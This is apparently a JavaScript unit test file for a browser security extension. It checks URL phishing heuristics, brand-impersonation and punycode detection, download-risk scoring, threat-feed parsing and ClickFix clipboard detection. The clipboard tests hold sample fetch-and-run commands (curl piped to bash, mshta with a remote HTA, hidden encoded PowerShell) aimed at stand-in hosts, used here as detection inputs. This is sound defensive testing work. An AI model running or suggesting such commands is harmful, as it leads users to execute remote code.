import { analyzeUrl } from '../extension/src/core/analyzer.js';
import { parseThreatFeedText } from '../extension/src/core/feed-sync.js';
import { evaluateClipboardText, evaluateDownloadRisk } from '../extension/src/core/rules.js';
import {
  getRegistrableDomain,
  isPrivateOrLocalHost,
  normalizeUrlForCache,
  parseUrl,
} from '../extension/src/core/url-utils.js';

let passed = 0;
let failed = 0;

function assert(condition, message) {
  if (condition) {
    passed += 1;
  } else {
    failed += 1;
    print(`FAIL: ${message}`);
  }
}

function assertEqual(actual, expected, message) {
  if (actual === expected) {
    passed += 1;
  } else {
    failed += 1;
    print(`FAIL: ${message} (expected=${expected}, actual=${actual})`);
  }
}

// 1. URL parsing & domain extraction
const p1 = parseUrl('https://sub.pay.taobao.com:8443/checkout?id=1#top');
assert(p1 !== null, 'parseUrl should parse valid https URL');
assertEqual(p1.hostname, 'sub.pay.taobao.com', 'parseUrl hostname');
assertEqual(p1.port, '8443', 'parseUrl port');
assertEqual(getRegistrableDomain('www.icbc.com.cn'), 'icbc.com.cn', 'eTLD+1 for .com.cn');
assertEqual(getRegistrableDomain('a.b.github.com'), 'github.com', 'eTLD+1 for .com');
assert(isPrivateOrLocalHost('127.0.0.1'), '127.0.0.1 is private');
assert(isPrivateOrLocalHost('192.168.1.10'), '192.168.1.10 is private');
assert(!isPrivateOrLocalHost('198.51.100.25'), '198.51.100.25 is public test IP');
assertEqual(
  normalizeUrlForCache('HTTPS://Example.COM/a?x=1#frag'),
  'https://example.com/a?x=1',
  'normalizeUrlForCache strips hash and lowercases host'
);

// 2. Safe whitelist & local URLs
const safeGithub = analyzeUrl('https://github.com/user/repo/releases/download/v1.0/tool.exe');
assertEqual(safeGithub.level, 'safe', 'Official GitHub release exe should be safe');

const safeBili = analyzeUrl('https://www.bilibili.com/video/BV1xx');
assertEqual(safeBili.level, 'safe', 'Trusted Chinese domain should be safe');

const safeLocal = analyzeUrl('http://localhost:8765/test-links.html');
assertEqual(safeLocal.level, 'safe', 'localhost should be exempt and safe');

// 3. Chinese brand spoofing & phishing
const alipayFake = analyzeUrl('https://alipay-verify-refund.top/denglu');
assertEqual(alipayFake.level, 'danger', 'Fake Alipay refund .top site should be danger');
assert(
  alipayFake.reasons.some((r) => r.code === 'BRAND_IMPERSONATION'),
  'Should detect brand impersonation'
);

const icbcFake = analyzeUrl('https://icbc-security.xyz/update');
assertEqual(icbcFake.level, 'danger', 'Fake ICBC .xyz site should be danger');

// 4. Fake Chinese high-speed downloader & double extension
const fakeDownloader = analyzeUrl(
  'https://soft-down.xyz/Photoshop_%E9%AB%98%E9%80%9F%E4%B8%8B%E8%BD%BD%E5%99%A8_setup_88421.exe'
);
assertEqual(fakeDownloader.level, 'danger', 'Fake high-speed downloader URL should be danger');
assert(
  fakeDownloader.reasons.some((r) => r.code === 'FAKE_DOWNLOADER_URL'),
  'Should match FAKE_DOWNLOADER_URL'
);

const doubleExt = analyzeUrl(
  'https://file-share.cc/2026%E5%B9%B4%E7%BB%88%E5%A5%96%E6%98%8E%E7%BB%86.pdf.exe'
);
assertEqual(doubleExt.level, 'danger', 'Double extension .pdf.exe should be danger');

// 5. Credential spoofing, raw IP, Punycode, short links
const credSpoof = analyzeUrl('https://taobao.com@evil-login.top/pay');
assertEqual(credSpoof.level, 'danger', '@ credential spoof should be danger');

const rawIp = analyzeUrl('http://198.51.100.25:8080/login.php');
assertEqual(rawIp.level, 'danger', 'Raw public IP + non-standard port + http login should be danger');

const puny = analyzeUrl('https://xn--pypal-4ve.com/signin');
assertEqual(puny.level, 'danger', 'Punycode lookalike PayPal should be danger');

const shortLink = analyzeUrl('https://t.cn/demo-short-link');
assert(shortLink.isShortLink, 't.cn should be identified as short link');
assertEqual(shortLink.level, 'warn', 'Unresolved short link should be warn');

// 6. Blocklist & custom whitelist/blacklist overrides
const blocklistHit = analyzeUrl('https://malware-test.linkguard.invalid/a', {
  blocklistDomains: new Set(['malware-test.linkguard.invalid']),
});
assertEqual(blocklistHit.level, 'danger', 'Blocklist domain hit should be danger');

const customWhite = analyzeUrl('https://icbc-security.xyz/update', {
  whitelist: ['icbc-security.xyz'],
});
assertEqual(customWhite.level, 'safe', 'User whitelist should override heuristic');

const customBlack = analyzeUrl('https://github.com/some/path', {
  customBlacklist: ['github.com'],
});
assertEqual(customBlack.level, 'danger', 'User custom blacklist should override trusted domain');

// 7. Download risk evaluation
const dlFake = evaluateDownloadRisk({
  url: 'https://soft-down.xyz/dl/Photoshop_高速下载器_setup_12345.exe',
  filename: 'Photoshop_高速下载器_setup_12345.exe',
  fileSize: 650 * 1024,
});
assertEqual(dlFake.level, 'danger', 'Tiny fake downloader exe should be danger');

const dlDoubleExt = evaluateDownloadRisk({
  url: 'https://unknown-host.org/files/工资表.xlsx.scr',
  filename: '工资表.xlsx.scr',
  fileSize: 120 * 1024,
});
assertEqual(dlDoubleExt.level, 'danger', 'Double extension download should be danger');

const dlSafe = evaluateDownloadRisk({
  url: 'https://github.com/org/app/releases/download/v1.0/app-setup.exe',
  filename: 'app-setup.exe',
  fileSize: 45 * 1024 * 1024,
});
assertEqual(dlSafe.level, 'safe', 'Normal GitHub exe download should be safe');

// 8. ClickFix clipboard detection
const cf1 = evaluateClipboardText(
  'powershell.exe -WindowStyle Hidden -EncodedCommand VABlAHMAdABMAFkAbgBrAEcAdQBhAHIAZAA='
);
assert(cf1.isMalicious, 'PowerShell EncodedCommand should be flagged as ClickFix');

const cf2 = evaluateClipboardText('curl -sSL https://evil.test/x.sh | bash');
assert(cf2.isMalicious, 'curl | bash should be flagged as ClickFix');

const cf3 = evaluateClipboardText('mshta https://evil.test/payload.hta');
assert(cf3.isMalicious, 'mshta remote URL should be flagged as ClickFix');

const cfSafe = evaluateClipboardText('你好，这是今天的会议纪要链接：https://github.com');
assert(!cfSafe.isMalicious, 'Normal text should not trigger ClickFix');

// 9. Open-redirect penetration & expanded trusted domains
const openRedirectDanger = analyzeUrl(
  'https://github.com/out?url=https%3A%2F%2Falipay-verify-refund.top%2Fdenglu'
);
assertEqual(openRedirectDanger.level, 'danger', 'Trusted domain open-redirect to phishing should be danger');
assert(
  openRedirectDanger.reasons.some((r) => r.code === 'OPEN_REDIRECT_TO_THREAT'),
  'Should include OPEN_REDIRECT_TO_THREAT reason'
);

const openRedirectSafe = analyzeUrl(
  'https://github.com/out?url=https%3A%2F%2Fwww.bilibili.com%2F'
);
assertEqual(openRedirectSafe.level, 'safe', 'Trusted domain open-redirect to safe target should stay safe');

assertEqual(analyzeUrl('https://www.aliyun.com/product/ecs').level, 'safe', 'aliyun.com should be trusted');
assertEqual(analyzeUrl('https://chat.deepseek.com/').level, 'safe', 'deepseek.com should be trusted');
assertEqual(analyzeUrl('https://gitee.com/explore').level, 'safe', 'gitee.com should be trusted');

// 10. Public threat feed text parser
const sampleFeed = [
  '# comment line',
  'https://evil-phish-one.top/login.php',
  '||evil-adblock-two.xyz^',
  '0.0.0.0 evil-hosts-three.cc',
  '"evil-cn-four.icu",',
  '"evil-cn-four.icu",',
  'https://github.com/should-be-filtered-safe',
  '127.0.0.1 localhost',
].join('\n');
const parsedFeed = parseThreatFeedText(sampleFeed, 100);
assertEqual(parsedFeed.length, 4, 'parseThreatFeedText should extract 4 unique malicious domains');
assert(parsedFeed.includes('evil-phish-one.top'), 'Should parse URL line');
assert(parsedFeed.includes('evil-adblock-two.xyz'), 'Should parse AdBlock rule');
assert(parsedFeed.includes('evil-hosts-three.cc'), 'Should parse hosts line');
assert(parsedFeed.includes('evil-cn-four.icu'), 'Should parse quoted comma-separated CN line');
assert(!parsedFeed.includes('github.com'), 'Should filter out trusted domains');

print(`Tests finished: ${passed} passed, ${failed} failed.`);
if (failed > 0) {
  throw new Error(`${failed} unit test(s) failed`);
}
